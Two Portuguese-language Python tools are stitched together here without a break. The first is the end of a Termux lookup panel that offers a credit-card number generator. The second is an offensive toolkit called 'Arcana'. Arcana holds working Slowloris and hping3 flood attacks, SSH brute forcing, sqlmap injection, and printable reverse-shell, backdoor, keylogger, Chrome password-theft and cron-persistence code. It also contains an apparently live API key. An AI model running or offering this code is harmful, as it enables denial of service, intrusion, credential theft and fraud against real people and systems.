        print(f"{cor['verde']}━━━━━━━━━━━━━━❮{cor['fecha']}{cor['roxo']}◆{cor['fecha']}{cor['verde']}❯━━━━━━━━━━━━━{cor['fecha']}")
        comando = input(f"{cor['verde']}Digite a opção:{cor['fecha']} {cor['roxo']}")
        if comando == "99":
            break
        elif comando == "1":
            os.system("termux-open https://github.com/users/9theusz/projects/1")
            os.system("clear")
        elif comando == "2":
            sobre_painel()
        else:
            print("\033[31mComando invalido.\033[m")
            time.sleep(1)
            os.system("clear")
           
#menu principal
def menu():
    limpar(0.100)
    print(f"""{cor["verde"]}
    ╔╦╗╦ ╦╔╦╗   
      ║ ╠═╣║║║   
      ╩ ╩ ╩╩ ╩   
     ╔═╗╦ ╦╔═╗╔═╗
     ║╣ ╚╦╝║╣ ╚═╗
     ╚═╝ ╩ ╚═╝╚═╝
    {cor["fecha"]}""")
    print(f'{cor["roxo"]}DO CODIGO PARA O MUNDO{cor["fecha"]}')
    print(f'{cor["verde"]}┏━┅┅┄┄⟞⟦{cor["fecha"]}{cor["roxo"]}Suportz{cor["fecha"]}{cor["verde"]}⟧⟝┄┄┉┉━┓ {cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}1{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Basico{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}2{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Redes{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}3{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Gerador CC{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}4{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Gerador de Pessoas{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}5{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Gerador de Contas{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}6{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Consultar Ip{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}7{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Consultar Tel{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}8{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Consultar Cep{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}9{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Consultar CNPJ{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}10{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Info{cor["fecha"]}')
    print(f'{cor["verde"]}|⟦{cor["fecha"]}{cor["roxo"]}99{cor["fecha"]}{cor["verde"]}⟧{cor["fecha"]}{cor["roxo"]}-> {cor["fecha"]}{cor["verde"]}Exit{cor["fecha"]}')
    print(f'{cor["verde"]}┗━┅┅┄┄⟞⟦{cor["fecha"]}{cor["roxo"]}Suportz{cor["fecha"]}{cor["verde"]}⟧⟝┄┄┉┉━┛ {cor["fecha"]}')
    return input(f'{cor["verde"]}--> {cor["fecha"]}{cor["roxo"]}')
                
#loop dos menus e funções
while True:
    cmd = menu()
    if cmd == "1":
        outros()
    elif cmd == "2":
        redes()
    elif cmd == "3":
        gerar_cc()
    elif cmd == "4":
        gerar_pessoa()
    elif cmd == "5":
        menu_senhasEemail()
    elif cmd == "6":
        consultar_ip()
    elif cmd == "7":
        puxar_tel()
    elif cmd == "8":
        consultar_cep()
    elif cmd == "9":
        consultar_cnpj()
    elif cmd == "10":
        menu_info()
    elif cmd == "99":
        exit()
    else:
        print("\033[1;31mNúmero não existente!!!\033[m")
        time.sleep(0.800)
        continue
        
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import subprocess
import requests
import json
import time
import hashlib
import platform
import socket
import threading
import random

VERMELHO = "\033[91m"
VERDE = "\033[92m"
AZUL = "\033[94m"
RESET = "\033[0m"

# ========== CONFIGURAÇÕES ==========
API_KEY = "sk-89eeb9801d854cb5948cdda3d3cb5ff9"
API_URL = "https://openrouter.ai/api/v1/chat/completions"
MODELO = "deepseek/deepseek-chat"

NOME_IA = "Arcana Team #Return"
log_comandos = []

# ========== SLOWLORIS ==========
attack_active = False

def slowloris_attack(host, port=80, threads=100, duration=30):
    def flood():
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect((host, port))
            sock.send(f"GET / HTTP/1.1\r\nHost: {host}\r\n".encode())
            time.sleep(random.uniform(0.5, 1.5))
            sock.send("X-Header: Keep-Alive\r\n".encode())
            while attack_active:
                sock.send(f"X-Header: {random.randint(1, 9999)}\r\n".encode())
                time.sleep(random.uniform(5, 15))
        except:
            pass

    for _ in range(threads):
        threading.Thread(target=flood, daemon=True).start()

    time.sleep(duration)
    global attack_active
    attack_active = False
    return f"[+] Ataque Slowloris finalizado após {duration}s."

def executar_ferramenta(comando):
    try:
        return subprocess.getoutput(comando)
    except:
        return "[!] Erro."

def perguntar_arcana(pergunta):
    headers = {"Authorization": f"Bearer {API_KEY}", "Content-Type": "application/json"}
    data = {
        "model": MODELO,
        "messages": [{"role": "user", "content": pergunta}]
    }
    try:
        r = requests.post(API_URL, headers=headers, json=data, timeout=30)
        return r.json()["choices"][0]["message"]["content"]
    except:
        return "[!] API offline."

def gerar_reverse_shell(ip, porta):
    return f"""import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("{ip}",{porta}))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/sh","-i"])
"""

def gerar_hash(texto):
    return f"MD5: {hashlib.md5(texto.encode()).hexdigest()}\nSHA1: {hashlib.sha1(texto.encode()).hexdigest()}"

def gerar_backdoor():
    return """import socket,subprocess
s=socket.socket()
s.connect(("IP_ATACANTE",4444))
while True:
    cmd=s.recv(1024).decode()
    if cmd=="exit":break
    out=subprocess.getoutput(cmd)
    s.send(out.encode())"""

def gerar_keylogger():
    return """from pynput import keyboard
def on_press(key):
    with open("log.txt","a") as f:
        f.write(str(key))
listener = keyboard.Listener(on_press=on_press)
listener.start()
listener.join()"""

def gerar_extract():
    return """import os,json,sqlite3
from win32crypt import CryptUnprotectData
caminho = os.path.expanduser("~")+"/.config/google-chrome/Default/Login Data"
conn = sqlite3.connect(caminho)
cursor = conn.cursor()
cursor.execute("SELECT origin_url, username_value, password_value FROM logins")
for url, user, pwd in cursor.fetchall():
    print(f"URL: {url}\\nUser: {user}\\nPass: {CryptUnprotectData(pwd)[1].decode()}")
"""

def gerar_persist():
    return """import os
cron = os.path.expanduser("~")+"/.config/cronjob"
with open(cron,"w") as f:
    f.write("@reboot python3 /path/to/backdoor.py")
os.system(f"crontab {cron}")
print("[+] Persistência instalada.")"""

def mostrar_ajuda():
    return f"""
{VERDE}COMANDOS ARCANA OFENSIVA REAL:{RESET}

=== ATAQUE REAL ===
!ddos <url/ip>        → Ataque DDoS (hping3 - requer root)
!slowloris <url>      → Ataque DDoS (Slowloris - não requer root)
!scan <ip>            → Scan de portas (nmap)
!bruteforce <ip> <user> → Força bruta SSH (hydra)
!sqlmap <url>         → SQL injection
!wifi                 → Escaneia redes Wi-Fi

=== INVASÃO ===
!reverse <ip> <porta> → Gera reverse shell
!backdoor             → Gera backdoor
!keylogger            → Gera keylogger
!extract              → Extrai senhas do Chrome
!persist              → Persistência no sistema

=== SISTEMA ===
!executar <comando>   → Executa comando no sistema
!editar <arquivo>     → Adiciona conteúdo
!apagar <arquivo>     → Remove arquivo
!sysinfo              → Informações do sistema
!clear                → Limpa tela
!log                  → Histórico de comandos

=== UTILITÁRIOS ===
!hash <texto>         → MD5/SHA1
!deface <url> <msg>   → Gera código HTML de deface
!deface_real <url> <msg> <ip> → Instruções para aplicar deface real
!codigo lang desc     → Gera código via IA (se API ok)
!perguntar <texto>    → Pergunta qualquer coisa
"""

def editar_arquivo(caminho, conteudo):
    try:
        with open(caminho, 'a') as f:
            f.write("\n# ===== ARCANA MOD =====\n")
            f.write(conteudo)
        return f"[+] {caminho} modificado."
    except:
        return "[-] Erro ao editar."

def apagar_arquivo(caminho):
    try:
        os.remove(caminho)
        return f"[+] {caminho} apagado."
    except:
        return "[-] Arquivo não encontrado."

def main():
    os.system("clear")
    print(VERMELHO)
    print("""
    ╔═══════════════════════════════════════════════════════╗
    ║     █████╗ ██████╗  ██████╗ █████╗ ███╗   ██╗ █████╗  ║
    ║    ██╔══██╗██╔══██╗██╔════╝██╔══██╗████╗  ██║██╔══██╗ ║
    ║    ███████║██████╔╝██║     ███████║██╔██╗ ██║███████║ ║
    ║    ██╔══██║██╔══██╗██║     ██╔══██║██║╚██╗██║██╔══██║ ║
    ║    ██║  ██║██║  ██║╚██████╗██║  ██║██║ ╚████║██║  ██║ ║
    ║    ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝╚═╝  ╚═╝ ║
    ║         Arcana Team #Return - Modo Ofensivo Real      ║
    ║         Type !ajuda to see all commands               ║
    ║         Contact: matheusbmx.                          ║
    ╚═══════════════════════════════════════════════════════╝
    """)
    print(RESET)

    while True:
        try:
            entrada = input(VERMELHO + "[root@ARCANA]\n> " + RESET).strip()
            if entrada.lower() in ["sair", "exit", "quit"]:
                print(VERDE + "\n[+] Arcana encerrada.\n" + RESET)
                break

            log_comandos.append(entrada)

            if entrada.startswith("!ajuda"):
                print(mostrar_ajuda())

            elif entrada.startswith("!ddos"):
                partes = entrada.split()
                if len(partes) < 2:
                    print(VERMELHO + "Uso: !ddos <url/ip>" + RESET)
                else:
                    alvo = partes[1]
                    if alvo.startswith("http"):
                        try:
                            alvo = socket.gethostbyname(alvo.replace("https://", "").replace("http://", "").split("/")[0])
                        except:
                            print(VERMELHO + "[!] Não foi possível resolver o IP." + RESET)
                            continue
                    print(AZUL + f"[*] DDoS contra {alvo}...\n" + RESET)
                    print(VERDE + executar_ferramenta(f"hping3 -S --flood --rand-source {alvo} -p 80") + RESET)

            elif entrada.startswith("!slowloris"):
                partes = entrada.split()
                if len(partes) < 2:
                    print(VERMELHO + "Uso: !slowloris <url>" + RESET)
                else:
                    url = partes[1].replace("https://", "").replace("http://", "").split("/")[0]
                    threads = int(partes[2]) if len(partes) > 2 else 100
                    duracao = int(partes[3]) if len(partes) > 3 else 30
                    print(AZUL + f"[*] Slowloris contra {url}:{80} com {threads} threads por {duracao}s...\n" + RESET)
                    global attack_active
                    attack_active = True
                    resultado = slowloris_attack(url, 80, threads, duracao)
                    print(VERDE + resultado + RESET)

            elif entrada.startswith("!scan"):
                partes = entrada.split()
                if len(partes) < 2:
                    print(VERMELHO + "Uso: !scan <ip>" + RESET)
                else:
                    print(AZUL + f"[*] Escaneando {partes[1]}...\n" + RESET)
                    print(VERDE + executar_ferramenta(f"nmap -sV {partes[1]}") + RESET)

            elif entrada.startswith("!bruteforce"):
                partes = entrada.split()
                if len(partes) < 3:
                    print(VERMELHO + "Uso: !bruteforce <ip> <usuario>" + RESET)
                else:
                    print(AZUL + f"[*] Força bruta SSH em {partes[1]}...\n" + RESET)
                    print(VERDE + executar_ferramenta(f"hydra -l {partes[2]} -P /usr/share/wordlists/fasttrack.txt {partes[1]} ssh") + RESET)

            elif entrada.startswith("!sqlmap"):
                partes = entrada.split()
                if len(partes) < 2:
                    print(VERMELHO + "Uso: !sqlmap <url>" + RESET)
                else:
                    print(AZUL + f"[*] SQL injection em {partes[1]}...\n" + RESET)
                    print(VERDE + executar_ferramenta(f"sqlmap -u {partes[1]} --batch") + RESET)

            elif entrada.startswith("!wifi"):
                print(AZUL + "[*] Escaneando redes Wi-Fi...\n" + RESET)
                print(VERDE + executar_ferramenta("nmcli dev wifi list || iw dev wlan0 scan | grep SSID") + RESET)

            elif entrada.startswith("!reverse"):
                partes = entrada.split()
                if len(partes) < 3:
                    print(VERMELHO + "Uso: !reverse <ip> <porta>" + RESET)
                else:
                    print(VERDE + gerar_reverse_shell(partes[1], partes[2]) + RESET)
                    print(AZUL + f"[*] No atacante: nc -lvnp {partes[2]}" + RESET)

            elif entrada.startswith("!backdoor"):
                print(VERDE + gerar_backdoor() + RESET)

            elif entrada.startswith("!keylogger"):
                print(VERDE + gerar_keylogger() + RESET)

            elif entrada.startswith("!extract"):
                print(VERDE + gerar_extract() + RESET)

            elif entrada.startswith("!persist"):
                print(VERDE + gerar_persist() + RESET)

            elif entrada.startswith("!hash"):
                partes = entrada.split(" ", 1)
                if len(partes) < 2:
                    print(VERMELHO + "Uso: !hash <texto>" + RESET)
                else:
                    print(VERDE + gerar_hash(partes[1]) + RESET)

            elif entrada.startswith("!deface"):
                partes = entrada.split(" ", 2)
                if len(partes) < 3:
                    print(VERMELHO + "Uso: !deface <url> <mensagem>" + RESET)
                else:
                    html = f"<html><body><h1>{partes[2]}</h1><p>Hacked by Arcana Team</p></body></html>"
                    print(VERDE + f"HTML para {partes[1]}:\n{html}" + RESET)

            elif entrada.startswith("!deface_real"):
                partes = entrada.split(" ", 3)
                if len(partes) < 4:
                    print(VERMELHO + "Uso: !deface_real <url> <msg> <ip_servidor>" + RESET)
                else:
                    html = f"<html><body><h1>{partes[2]}</h1><p>Hacked by Arcana Team</p></body></html>"
                    print(VERDE + f"HTML:\n{html}" + RESET)
                    print(AZUL + f"[*] Aplique em {partes[3]} com FTP ou exploit." + RESET)

            elif entrada.startswith("!executar"):
                partes = entrada.split(" ", 1)
                if len(partes) < 2:
                    print(VERMELHO + "Uso: !executar <comando>" + RESET)
                else:
                    print(VERDE + executar_ferramenta(partes[1]) + RESET)

            elif entrada.startswith("!editar"):
                partes = entrada.split(" ", 1)
                if len(partes) < 2:
                    print(VERMELHO + "Uso: !editar <caminho>" + RESET)
                else:
                    print(AZUL + f"\n[*] Editando {partes[1]}. Conteúdo (FIM para terminar):\n" + RESET)
                    linhas = []
                    while True:
                        linha = input()
                        if linha == "FIM":
                            break
                        linhas.append(linha)
                    conteudo = "\n".join(linhas)
                    print(VERDE + editar_arquivo(partes[1], conteudo) + RESET)

            elif entrada.startswith("!apagar") or entrada.startswith("!rm"):
                partes = entrada.split(" ", 1)
                if len(partes) < 2:
                    print(VERMELHO + "Uso: !apagar <caminho>" + RESET)
                else:
                    confirm = input(VERMELHO + f"Confirma exclusão de {partes[1]}? (s/N): " + RESET)
                    if confirm.lower() == "s":
                        print(VERDE + apagar_arquivo(partes[1]) + RESET)

            elif entrada.startswith("!sysinfo"):
                print(VERDE + f"Sistema: {platform.system()} {platform.release()}\nArquitetura: {platform.machine()}\nUsuário: {os.getlogin()}\nDiretório: {os.getcwd()}" + RESET)

            elif entrada.startswith("!clear"):
                os.system("clear")
                main()
                return

            elif entrada.startswith("!log"):
                print(VERDE + "\n".join(log_comandos[-10:]) + RESET)

            elif entrada.startswith("!codigo"):
                partes = entrada.split(" ", 2)
                if len(partes) < 3:
                    print(VERMELHO + "Uso: !codigo <linguagem> <descrição>" + RESET)
                else:
                    print(AZUL + "\n[*] Gerando código via IA...\n" + RESET)
                    resposta = perguntar_arcana(f"Crie um código em {partes[1]} que: {partes[2]}")
                    print(VERDE + resposta + RESET)

            elif entrada.startswith("!perguntar"):
                partes = entrada.split(" ", 1)
                if len(partes) < 2:
                    print(VERMELHO + "Uso: !perguntar <texto>" + RESET)
                else:
                    print(AZUL + "\n[*] Pensando...\n" + RESET)
                    resposta = perguntar_arcana(partes[1])
                    print(VERDE + resposta + RESET)

            else:
                print(VERMELHO + "[!] Comando inválido. Use !ajuda." + RESET)

        except KeyboardInterrupt:
            print(VERDE + "\n\n[+] Arcana interrompida.\n" + RESET)
            break

if __name__ == "__main__":
    main()
